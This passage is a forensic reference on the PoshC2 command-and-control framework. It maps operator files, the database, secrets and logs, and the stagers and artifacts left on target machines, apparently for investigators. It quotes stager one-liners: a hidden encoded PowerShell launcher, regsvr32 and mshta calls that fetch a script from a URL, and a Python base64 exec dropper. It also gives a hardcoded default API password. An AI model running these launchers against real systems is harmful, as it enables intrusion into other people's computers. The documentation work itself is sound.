# PoshC2

PoshC2 is an open-source C2 (command and control) framework from Nettitude, released under the
BSD 3-Clause license ([LICENSE:1-3](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/LICENSE#L1-L3)). C2 software lets an operator control
programs planted on compromised computers. Those programs are called implants: PoshC2 has
PowerShell, C#, native Windows, Python, macOS JXA (JavaScript for Automation) and native Linux
implants, each started by a small first-stage program called a dropper or stager. The operator runs
a Python server (`posh-server`), one or more text consoles (`posh`, the "ImplantHandler") and an
optional web API (`start_api.py`), all sharing one project folder under `/var/poshc2/` and one
database. PoshC2 has no AI or MCP (Model Context Protocol, the interface AI agents use to call
tools) surface.

## Source and evidence

No real install. Every claim rests on the source of
[nettitude/PoshC2](https://github.com/nettitude/PoshC2) at commit
[`44ed6c0`](https://github.com/nettitude/PoshC2/commit/44ed6c056bab73c9326e536fa64322c1bbb812fc),
dated 2025-06-21, the head of the default branch. The clone was shallow and held no tags, so no
release tag is compared with it. Nothing was built, installed or run. The clone holds no agent
instruction files (`CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, `.claude/`, `.mcp.json`).

Some parts ship only as compiled files, and what they do on a target is not determined: the C#
implant core and the native Windows implant (`resources/payload-templates/Sharp_v4_x64_dll.b64`,
`Unmanaged_x64_Shellcode.b64` and their siblings), the native Linux dropper and implant core
(`resources/payload-templates/dropper`, `stage2core.so`), and the tool binaries under
`resources/modules/`. The C# dropper (`resources/payload-templates/sharp-dropper/`), the
PowerShell, Python and JXA templates and the PowerShell modules are text and were read.

## Operator host

### Server and client state

Everything the server and the consoles keep sits under `/var/poshc2/`, an absolute folder that is
not under a home and does not depend on the working folder. The Python code fixes it as a constant
([Config.py:9-11](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L9-L11)) and refuses to start without
`/var/poshc2/CURRENT_PROJECT` ([Config.py:13-15](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L13-L15)). The shell
wrappers use `/private/var/poshc2` on macOS and `/var/poshc2` elsewhere
([_posh-common:11-18](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/_posh-common#L11-L18)).

- `/var/poshc2/config-template.yml`, copied there at install
  ([Install.sh:164-165](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/Install.sh#L164-L165)).
- `/var/poshc2/CURRENT_PROJECT`, the name of the active project, written by `posh-project -n` and
  `-s` ([posh-project:26-28](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-project#L26-L28),
  [posh-project:42](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-project#L42)). Several project folders can sit side
  by side; only the one named here is used.
- `/var/poshc2/<project>/`, the project folder, named by the operator. It holds:
  - `config.yml`, the project's settings, a copy of the template
    ([posh-project:28](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-project#L28)). The template's header says its
    values are loaded into the database on first run and later changed through commands or a new
    project ([config-template.yml:1-3](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L1-L3)).
  - `PoshC2.SQLite`, the database, when `DatabaseType` is `SQLite` (the default); with
    `PostgreSQL` the database lives on the server named by `PostgresConnectionString`
    ([Config.py:52-59](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L52-L59),
    [config-template.yml:30-31](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L30-L31)).
  - `downloads/`, `reports/` and `payloads/`, created by the server
    ([C2Server.py:327-339](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L327-L339)).
  - `downloads/` receives files taken from targets under the name the implant sent, with `-<n>`
    added before the extension when the name is taken
    ([Tasks.py:287-298](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Tasks.py#L287-L298)); screenshots
    `<target user>-<UTC yyyymmddHHMMSS>_<random id>.png` and
    `<target user>-QuickDraw-<UTC time>.png`
    ([Tasks.py:196-199](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Tasks.py#L196-L199),
    [Tasks.py:214-217](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Tasks.py#L214-L217)); BloodHound data (BloodHound maps
    Active Directory relationships) as `bloodhound-<UTC time>_<id>.bin`
    ([Tasks.py:238-240](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Tasks.py#L238-L240)); and module output as
    `<module>_<host>_<UTC yyyymmddHHMMSS>.txt` ([Tasks.py:23-29](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Tasks.py#L23-L29)).
  - `reports/` holds the reports the console writes on request: one `<table>.csv` and
    `<table>.html` per database table, `PoshC2.dot` and `PoshC2.png`, `opsec.txt`, and
    `background-data.txt`, which background tasks append to
    ([CSV.py:37](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/reporting/CSV.py#L37),
    [HTML.py:29](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/reporting/HTML.py#L29),
    [HTML.py:127-130](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/reporting/HTML.py#L127-L130),
    [ImplantHandler.py:1733](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/ImplantHandler.py#L1733),
    [Tasks.py:107-108](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Tasks.py#L107-L108)).
  - `payloads/` holds the generated stagers (see [Files written](#files-written)). When the
    server finds the payload settings changed, it deletes any `payloads_old/`, renames
    `payloads/` to `payloads_old/` and writes a new set, so one earlier set survives
    ([C2Server.py:417-423](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L417-L423)).
  - `rewrite-rules.txt`, Apache rewrite rules for a redirector in front of the server, and
    `urls.txt`, a copy of the URL list ([C2Server.py:368-382](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L368-L382)).
  - `quickstart.txt`, the payload one-liners and paths the server printed
    ([C2Server.py:401](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L401)).
  - `posh.crt` and `posh.key`, the server's TLS certificate and private key
    ([Cert.py:7-8](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Cert.py#L7-L8), [Cert.py:38-39](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Cert.py#L38-L39)).
  - The console's prompt histories, plain text written by the `prompt_toolkit` library's
    `FileHistory`, one file per prompt: `.server-history` for the main console
    ([ImplantHandler.py:167](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/ImplantHandler.py#L167)), one
    per implant family (`.sharp-history`, `.unmanaged-history`, `.ps-history`, `.jxa-history`,
    `.linux-history`, `.python-history`;
    [ImplantType.py:71-83](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/ImplantType.py#L71-L83)), and answers to payload
    and proxy prompts (`.payload-history`, `.upload-history`, `.shellcode-history`,
    `.create-payload-history`, `.create-daisy-payload-history`, `.comms-history`,
    `.beacon-history`, `.user-agents-history`, `.host-headers-history`,
    `.protocol-and-domain-history`, `.comma-separated-urls-history`, `.proxy-history`,
    `.proxy-history-answer`, `.proxy-username`, `.proxy-password`; for example
    [PSHandler.py:331](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/PSHandler.py#L331),
    [SharpHandler.py:513-528](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/SharpHandler.py#L513-L528)).
    The `history` and search commands read these files back
    ([ImplantHandler.py:1638](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/ImplantHandler.py#L1638),
    [CommonCommands.py:118](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/CommonCommands.py#L118)).
- The install folder, `/opt/PoshC2` by default or the `-p` argument of `Install.sh`, holds the
  code, `resources/` (templates, modules, binaries) and the `pipenv` environment, not state
  ([Install.sh:35-40](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/Install.sh#L35-L40), [Install.sh:59](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/Install.sh#L59)). The
  install links the `posh*` commands into `/usr/local/bin/`
  ([Install.sh:140-151](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/Install.sh#L140-L151)) and copies the systemd units
  `poshc2.service` and `poshc2.api.service` into `/lib/systemd/system/`, which run
  `posh-server` and `posh-api-server` as root
  ([Install.sh:168-169](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/Install.sh#L168-L169),
  [poshc2.service:4-7](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/poshc2.service#L4-L7),
  [poshc2.api.service:4-7](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/poshc2.api.service#L4-L7)).

The database tables are `urls`, `implants`, `tasks`, `new_tasks`, `autoruns`, `c2_server`,
`creds`, `opsec_entries`, `c2_messages`, `power_status`, `hosted_files` and `mitre_ttps`
([Model.py:5-325](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Model.py#L5-L325)). The record of operator activity
is `tasks`:

| Column | Holds |
| --- | --- |
| `id` | task number |
| `implant_id`, `implant_numeric_id` | the implant, joining `implants.id` and `implants.numeric_id` |
| `command` | the command as sent |
| `output` | the result text |
| `user` | the operator name the console was started with |
| `sent_time`, `completed_time` | UTC text `YYYY-MM-DD HH:MM:SS`, to the second, with no zone marker |
| `child_implant_id` | the implant a relayed task went to |

The columns are at [Model.py:79-90](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Model.py#L79-L90); the times are
written at [Tasks.py:542](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Tasks.py#L542) and
[Helpers.py:75-78](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Helpers.py#L75-L78). `implants` holds each
target's `user`, `hostname`, `ip_address` (address and source port), `domain`, `process_id`,
`process_name`, its per-session `encryption_key`, and `first_seen` and `last_seen` in the same
UTC form ([Model.py:32-52](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Model.py#L32-L52),
[ImplantExtensions.py:21-31](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/ImplantExtensions.py#L21-L31),
[Tasks.py:45-46](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Tasks.py#L45-L46)). `opsec_entries` holds operator notes
with `owner` and a `date` in the form `%Y-%m-%d %H:%M`, offered as the current UTC time and
editable by the operator ([Model.py:226-233](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Model.py#L226-L233),
[ImplantHandler.py:630-632](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/ImplantHandler.py#L630-L632)).

Deleting a project with `posh-project -d` runs `rm -rf` on its folder, which removes the
SQLite database, the downloads and the histories together
([posh-project:102](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-project#L102)); a PostgreSQL project's database
stays on its server.

The Docker scripts use no named volume and no Compose file: they bind-mount the host's projects
folder at `/var/poshc2` inside the container (image `m0rv4i/poshc2`), so the state is the same
host folder ([_posh-common:20-22](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/_posh-common#L20-L22),
[_posh-common:66-67](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/_posh-common#L66-L67),
[posh-docker-server:36](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-docker-server#L36),
[posh-docker:35-38](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-docker#L35-L38)). The PowerShell module for a
Windows Docker host mounts a folder the operator names (`-LocalPoshC2ProjectDir`) instead
([PoshC2.psm1:137-143](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/PoshC2.psm1#L137-L143)).

### AI and MCP surfaces

None found. A search of the whole tree for `openai`, `anthropic`, `llm` and `mcp` matched only
binary files (`resources/modules/`, `resources/SharpSocks/SharpSocksServer.zip`) and the word
list `resources/wordlist.txt`, none of them part of an AI integration.

### Credentials and secrets

- `config.yml` holds `PostgresConnectionString` with its password, `Slack_BotToken`,
  `Pushover_APIToken` and `Pushover_APIUser`, `JenkinsKey`, `NexusKey`, `PBindSecret` and
  `XOR_KEY` ([config-template.yml:31](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L31),
  [config-template.yml:53](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L53),
  [config-template.yml:59](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L59),
  [config-template.yml:66-68](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L66-L68),
  [config-template.yml:71-72](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L71-L72),
  [config-template.yml:78](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L78)). The Slack and Pushover values
  are copied into the `c2_server` table when the database is created
  ([C2Server.py:341-367](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L341-L367)).
- `c2_server.encryption_key` is the key the stagers share; `implants.encryption_key` holds each
  implant's session key; `urls` and `c2_server` hold proxy user names and passwords; `creds` holds
  credentials captured from targets (`domain`, `username`, `password`, `hash`)
  ([Model.py:13-14](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Model.py#L13-L14),
  [Model.py:41](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Model.py#L41),
  [Model.py:150](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Model.py#L150),
  [Model.py:204-212](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Model.py#L204-L212)).
- `posh.key` is the TLS private key ([Cert.py:39](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Cert.py#L39)).
- `.proxy-password` holds what the operator typed at both the SharpSocks proxy domain prompt and
  the proxy password prompt, since both open that one history file
  ([SharpHandler.py:513-528](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/SharpHandler.py#L513-L528)).
- The web API has one login fixed in code, `poshc2` with password `change_on_install`
  ([start_api.py:52-58](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/start_api.py#L52-L58)).
- Identities: the operator name is whatever was given to `posh -u` or typed at the prompt, and
  is stored in `tasks.user`, `new_tasks.user` and `opsec_entries.owner`
  ([ImplantHandler.py:1862-1871](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/ImplantHandler.py#L1862-L1871)).
  Target user, host and address are in `implants` and in the screenshot and BloodHound file names
  under `downloads/`.

### Relocation

The projects folder cannot be moved: it is a constant with a source comment saying it should one
day come from an environment variable ([Config.py:9-11](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L9-L11)).
No home folder, XDG variable or registry value is read by the server or console.

| Method | Name | Moves | Replaces | Source |
| --- | --- | --- | --- | --- |
| Active-project file | `/var/poshc2/CURRENT_PROJECT` | Which project folder the server and console use | none | [Config.py:23-28](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L23-L28), [posh-project:32-43](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-project#L32-L43) |
| Config-file keys | `DatabaseType`, `PostgresConnectionString` in `<project>/config.yml` | The database, to a PostgreSQL server | `<project>/PoshC2.SQLite` | [Config.py:52-57](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L52-L57) |
| Shell scripts' platform choice | `get_posh_projects_dir` in `_posh-common` | The projects folder the shell wrappers use, `/private/var/poshc2` on macOS; the Python side still opens `/var/poshc2/` | `/var/poshc2` | [_posh-common:11-18](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/_posh-common#L11-L18) |
| Install argument | `Install.sh -p <folder>` | The install folder (code, not state); the folder holding `Install.sh` is used when it holds the code | `/opt/PoshC2` | [Install.sh:35-40](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/Install.sh#L35-L40), [Install.sh:59](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/Install.sh#L59), [Config.py:18](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L18) |
| Environment variable | `POSHC2_INSTALL_DIR` | The install folder the macOS shell wrappers use when not run through a link (Docker development) | `/opt/PoshC2` | [_posh-common:24-34](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/_posh-common#L24-L34) |
| Docker bind mount | `-v "$POSH_PROJECTS_DIR:/var/poshc2"`; on Windows `-LocalPoshC2ProjectDir` | The host folder that holds the projects of a Docker run | `/var/poshc2` | [posh-docker-server:36](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-docker-server#L36), [PoshC2.psm1:143](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/PoshC2.psm1#L143) |

An investigator finds the values in `/var/poshc2/CURRENT_PROJECT`, the project's `config.yml`,
the links in `/usr/local/bin/` (which point into the install folder), and the shell history of
the commands above.

### Logs and temp files

- `webserver.log` in the project folder gets an access-log line for each request, with the client
  address, time, request line and user agent, and, for every GET and POST, the path and all
  request headers; for a POST it also writes the body
  ([C2Server.py:46-52](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L46-L52),
  [C2Server.py:87](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L87),
  [C2Server.py:289-290](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L289-L290),
  [C2Server.py:523-524](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L523-L524)). The bodies are the implants'
  encrypted results.
- `poshc2_server.log` and `poshc2_api_server.log` in the project folder hold the server's and the
  API's console output, appended through `tee` when they are started with `posh-server` and
  `posh-api-server` (also the systemd units' commands)
  ([posh-server:18](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-server#L18),
  [posh-api-server:18](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-api-server#L18)).
- `/tmp/pythoncore.py` is overwritten each time a Python implant registers, with that implant's
  core, holding its session key and the server's URLs; nothing removes it
  ([ImplantExtensions.py:56-67](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/ImplantExtensions.py#L56-L67)).
- No telemetry was found (searched: `telemetry`, `posthog`, `sentry`, `langfuse`). Slack and
  Pushover notifications send event text off the host when `EnableNotifications` is changed from
  its default `"No"` ([config-template.yml:50](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L50)).

## Victim host

### Files written

The server writes a full set of stagers into `<project>/payloads/` every time it creates or
regenerates payloads; the operator then delivers one to a target. A name prefix is empty for the
first set and chosen by the operator for later sets
([Payloads.py:800-825](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L800-L825)). These are the default
names an investigator may find on a target:

| File | What it is | Source |
| --- | --- | --- |
| `payload.txt`, `payload.bat` | PowerShell dropper text; a batch line `powershell -exec bypass -Noninteractive -windowstyle hidden -e <base64>` that unpacks a gzip-compressed copy with `IEX` | [Payloads.py:153-169](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L153-L169) |
| `dropper_ps_v2.exe`, `dropper_ps_v4.exe` | .NET programs that run the PowerShell dropper inside their own process, built from `Sharp_Posh_Stager.cs` | [Payloads.py:201-215](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L201-L215), [Sharp_Powershell_Runner.cs:33-39](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/Sharp_Powershell_Runner.cs#L33-L39) |
| `dropper_cs.exe`, `pbind_cs.exe`, `fcomm_cs.exe` | C# droppers for HTTP, named-pipe and file channels, compiled as `System.Config.Manager.exe` and renamed; assembly title `System.Config.Manager.exe`, product `Config Manager`, copyright `Copyright ©  2021`, GUID `D04EC694-31D4-4075-9E29-1650D6477AD3` | [Payloads.py:190-198](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L190-L198), [Payloads.py:259-261](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L259-L261), [AssemblyInfo.cs:7-22](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/Properties/AssemblyInfo.cs#L7-L22) |
| `windows_config.bin` | Native Windows implant settings as NUL-separated `key=value` text (`key=`, `urlid=`, `url_suffix2=`, `domain_front_hdr=`, `server_clean=`, `ua=`, `proxy_url=`, `proxy_user=`, `proxy_pass=`, `sleep_time=`, `kill_date=`), ending `CONFIG_END` | [Payloads.py:349-379](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L349-L379) |
| `Posh_v2_x86_Shellcode.bin`, `Posh_v4_x64_Shellcode.bin`, `Sharp_v4_x64_Shellcode.bin`, `PBindSharp_v4_*`, `FCommSharp_v4_*`, `Unmanaged_x64_Shellcode.bin` and the like | Shellcode (raw machine code to inject into a process), each with a `.b64` copy | [Payloads.py:440-492](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L440-L492) |
| `<type>_DotNet2JS.js`, `<type>_msbuild.xml`, `<type>_csc.cs` | Loaders for script hosts, for MSBuild (an inline task loading `Microsoft.Build.Tasks.v4.0.dll` from `C:\Windows\Microsoft.Net\Framework\v4.0.30319\`, with a random task name) and for the C# compiler | [Payloads.py:536-580](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L536-L580), [Payloads.py:592-670](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L592-L670), [msbuild.xml:1-8](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/msbuild.xml#L1-L8) |
| `Launcher.hta`, `rg_sct.xml`, `cs_sct.xml` | An HTML application titled `Microsoft HTA` and two script components; `quickstart.txt` pairs them with `regsvr32 /s /n /u /i:<url> scrobj.dll` and `mshta.exe 'vbscript:GetObject("script:<url>")(window.close)'` | [Payloads.py:494-523](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L494-L523), [dropper.hta:3](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/dropper.hta#L3) |
| `dropper_jxa.js` | macOS JXA dropper | [Payloads.py:672-702](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L672-L702) |
| `py_dropper.sh`, `py_dropper.py` | Python dropper: `echo "import sys,base64;exec(base64.b64decode('<base64>'));" \| python2 &` | [Payloads.py:704-732](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L704-L732) |
| `native_dropper`, `linux_config.bin` | The prebuilt Linux ELF with a `.configuration` section replaced by the NUL-separated settings | [Linux.py:46-89](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Linux.py#L46-L89) |

Files the implants and modules write on the target:

- **FComm channel file (Windows).** The C# file-channel dropper creates
  `C:\Users\Public\Public.ost` (and its folder), writes an `INIT` record holding its host details,
  and deletes the file when it shuts down
  ([FileComms.cs:31-65](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/FileComms.cs#L31-L65),
  [FileComms.cs:72-77](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/FileComms.cs#L72-L77)). The
  path is the `FCommFilePath` setting
  ([config-template.yml:62](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L62)).
- **Share-lure files (Windows).** `Write-SCFFile` writes `~T0P0092.jpg.scf` whose icon points at
  `\\<address>\remote.ico`; `Write-INIFile` writes a hidden `desktop.ini` whose icon points at
  `\\<address>\resource.dll`. A user opening the folder makes Windows contact that share
  ([Stage2-Core.ps1:133-150](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Stage2-Core.ps1#L133-L150)).
- **Python implant (Linux and macOS).** `sai` writes `/tmp/<uuid hex>.sh` and runs it with `sh`,
  removing it only when asked; `keylog` writes keystrokes to `/tmp/<uuid hex>` and starts a `ruby`
  process ([Implant-Core.py:22-32](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/Implant-Core.py#L22-L32),
  [Implant-Core.py:51-64](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/Implant-Core.py#L51-L64)). Its
  screenshot command is `screencapture -x /tmp/s;base64 /tmp/s;rm /tmp/s`
  ([PyHandler.py:176](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/PyHandler.py#L176)).
- **JXA implant (macOS).** The screenshot command is `screencapture -Cx /Users/Shared/a.png`, and
  the command contains no removal of the file
  ([JxaHandler.py:234-238](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/JxaHandler.py#L234-L238)).
- **Temp files of PowerShell modules.** `installexe-persistence` expects
  `%TEMP%\Winlogon.exe` (see [Persistence](#persistence)). Other shipped modules (the UAC-bypass
